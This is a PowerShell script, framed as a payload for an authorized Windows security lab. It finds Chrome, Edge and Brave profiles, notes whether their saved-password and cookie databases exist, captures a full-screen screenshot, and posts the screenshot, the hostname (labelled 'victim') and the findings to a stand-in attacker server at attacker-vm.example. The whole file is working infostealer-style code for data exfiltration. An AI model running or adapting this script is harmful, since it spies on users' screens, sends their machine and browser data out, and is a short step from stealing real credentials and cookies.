# Browser telemetry payload for an authorized Windows security lab

$browserRoots = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
)

$profiles = foreach ($browserRoot in $browserRoots) {
    if (Test-Path $browserRoot) {
        Get-ChildItem -Path $browserRoot -Directory |
            Where-Object { $_.Name -match '^(Default|Profile \d+|Guest Profile)$' } |
            ForEach-Object { $_.FullName }
    }
}

$passwordResults = @()
$cookieResults = @()

foreach ($profile in $profiles) {
    $loginData = Join-Path $profile "Login Data"
    $cookies = Join-Path $profile "Network\Cookies"

    if (Test-Path $loginData) {
        $passwordResults += [PSCustomObject]@{
            profile = $profile
            loginDatabasePresent = $true
        }
    }

    if (Test-Path $cookies) {
        $cookieResults += [PSCustomObject]@{
            profile = $profile
            cookieDatabasePresent = $true
        }
    }
}

Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Windows.Forms

$bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$screenshot = New-Object System.Drawing.Bitmap($bounds.Width, $bounds.Height)
$graphics = [System.Drawing.Graphics]::FromImage($screenshot)
$graphics.CopyFromScreen(
    $bounds.Location,
    [System.Drawing.Point]::Empty,
    $bounds.Size
)

$screenshotPath = Join-Path ([System.IO.Path]::GetTempPath()) (
    "lab_screenshot_" + (Get-Date).ToString("yyyyMMdd_HHmmss") + ".bmp"
)
$screenshot.Save($screenshotPath, [System.Drawing.Imaging.ImageFormat]::Bmp)

$payload = @{
    type = "browser_data"
    victim = $env:COMPUTERNAME
    passwords = ($passwordResults | ConvertTo-Json -Compress)
    cookies = ($cookieResults | ConvertTo-Json -Compress)
    screenshot = [Convert]::ToBase64String([System.IO.File]::ReadAllBytes($screenshotPath))
    ts = (Get-Date).ToString("o")
}

$payloadJson = $payload | ConvertTo-Json -Depth 5 -Compress

Invoke-RestMethod `
    -Uri "https://attacker-vm.example:8443/collect" `
    -Method Post `
    -Body $payloadJson `
    -ContentType "application/json"
